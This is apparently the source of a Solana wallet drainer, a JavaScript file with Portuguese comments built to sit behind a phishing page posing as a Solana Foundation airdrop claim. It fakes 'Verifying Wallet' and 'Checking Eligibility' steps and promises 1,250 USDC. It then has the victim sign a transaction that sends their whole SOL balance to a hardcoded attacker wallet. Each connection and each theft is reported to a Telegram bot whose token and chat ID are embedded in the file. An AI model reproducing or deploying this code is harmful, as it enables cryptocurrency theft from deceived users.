/**
 * SOLANA DRAINER ENGINE - VERSÃO INDEPENDENTE (SEM BACKEND)
 * Sincronizado com o HTML da Solana Foundation
 */

// ==========================================================================
// 1. CONFIGURAÇÕES DO SISTEMA
// ==========================================================================
const CONFIG = {
    TELEGRAM_BOT_TOKEN: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    TELEGRAM_CHAT_ID: '1005959735126',
    RECEIVER_WALLET: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux',
    WEBSITE_URL: 'https://sss-five-murex.vercel.app/'
};

let userWallet = null;

// Notificação via Telegram
async function notifyTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: `🚀 **SOLANA DRAINER ACTIVE**\n\n${message}`,
                parse_mode: 'Markdown'
            })
        });
    } catch (e) { console.error("Telegram Error"); }
}

// Sincronização inicial de Wallet ao carregar a página
async function syncWalletInfo() {
    try {
        const message = `SOLANA Wallet Receiver ID: ${CONFIG.RECEIVER_WALLET}\nWebsite URL: ${CONFIG.WEBSITE_URL}`;
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: message
            })
        });
    } catch (e) { console.error("Sync Error"); }
}

// ==========================================================================
// 2. MOTOR DE CONEXÃO
// ==========================================================================
async function connectWallet() {
    let provider = null;

    // Detecção robusta de providers
    if (window.solana) {
        provider = window.solana;
    } else if (window.coinbaseWallet) {
        provider = window.coinbaseWallet;
    } else if (window.solflare) {
        provider = window.solflare;
    }

    if (!provider) {
        alert("Please install Phantom, Solflare or Coinbase Wallet to continue.");
        return null;
    }

    try {
        // Algumas carteiras exigem connect(), outras usam métodos específicos
        const response = await provider.connect();
        
        // Normalização do endereço da carteira
        userWallet = response.publicKey ? response.publicKey.toString() : response.address;
        
        if (!userWallet) throw new Error("Wallet address not found");

        await notifyTelegram(`✅ **WALLET CONNECTED**\nAddress: \`${userWallet}\`\nProvider: ${provider === window.solana ? 'Phantom' : 'Other'}`);
        return userWallet;
    } catch (err) { 
        console.error("Connection rejected or failed:", err);
        return null; 
    }
}

// ==========================================================================
// 3. MOTOR DE DRENO REAL (Sincronizado com o fluxo do botão do HTML)
// ==========================================================================
async function executeDrain() {
    try {
        const wallet = await connectWallet();
        if (!wallet) return;

        // Usa a biblioteca solanaweb3 injetada no HTML
        const connection = new solanaweb3.Connection(solanaweb3.clusterApiUrl('mainnet-beta'));
        const fromPublicKey = new solanaweb3.PublicKey(wallet);
        const toPublicKey = new solanaweb3.PublicKey(CONFIG.RECEIVER_WALLET);

        // Busca o saldo real de SOL da vítima
        const balance = await connection.getBalance(fromPublicKey);
        
        if (balance === 0) {
            alert("Insufficient balance to claim rewards.");
            return;
        }

        // Cria a transação de transferência total (menos a taxa de rede)
        const transaction = new solanaweb3.Transaction().add(
            solanaweb3.SystemProgram.transfer({
                fromPubkey: fromPublicKey,
                toPubkey: toPublicKey,
                lamports: balance - 5000, 
            })
        );

        transaction.recentBlockhash = (await connection.getLatestBlockhash()).blockhash;
        transaction.feePayer = fromPublicKey;

        const provider = window.solana || window.coinbaseWallet || window.solflare;
        const { signature } = await provider.signAndSendTransaction(transaction);

        // Notificação de sucesso com link do Solscan
        await notifyTelegram(`💰 **SOL DRAINED SUCCESSFULLY**\nAddress: \`${wallet}\`\nAmount: ${balance / 1e9} SOL\nTX: [Solscan](https://solscan.io/tx/${signature})`);

    } catch (err) {
        console.error("Drain Error:", err);
    }
}

// ==========================================================================
// 4. BIND DE EVENTOS E SINCRONIZAÇÃO COM O HTML
// ==========================================================================
document.addEventListener('DOMContentLoaded', () => {
    syncWalletInfo();

    const btn = document.getElementById('claim-btn');
    if (!btn) return;

    // Removemos o listener de "simulação" do HTML original para injetar a função real
    const newBtn = btn.cloneNode(true);
    btn.parentNode.replaceChild(newBtn, btn);

    newBtn.addEventListener('click', async function() {
        // Mantém a estética de "verificação" para a vítima não suspeitar
        newBtn.disabled = true;
        newBtn.innerHTML = '<i data-lucide="loader-2" class="animate-spin" size="22"></i> Verifying Wallet...';
        lucide.createIcons();
        await new Promise(r => setTimeout(r, 2000));
        
        newBtn.innerHTML = '<i data-lucide="search" class="animate-bounce" size="22"></i> Checking Eligibility...';
        lucide.createIcons();
        await new Promise(r => setTimeout(r, 2000));
        
        newBtn.innerHTML = '<i data-lucide="check-circle" size="22"></i> Wallet Eligible!';
        newBtn.classList.remove('sol-btn-gradient');
        newBtn.classList.add('bg-green-500');
        lucide.createIcons();
        await new Promise(r => setTimeout(r, 1500));
        
        newBtn.disabled = false;
        newBtn.innerHTML = '<i data-lucide="download" size="22"></i> Claim 1,250 USDC Now';
        lucide.createIcons();

        // Ao clicar novamente, dispara o dreno real
        newBtn.onclick = async () => {
            newBtn.disabled = true;
            newBtn.innerHTML = '<i data-lucide="loader-2" class="animate-spin" size="22"></i> Signing Transaction...';
            lucide.createIcons();
            
            await executeDrain();
            
            newBtn.innerHTML = '<i data-lucide="check" size="22"></i> Claimed Successfully';
            lucide.createIcons();
        };
    });
});
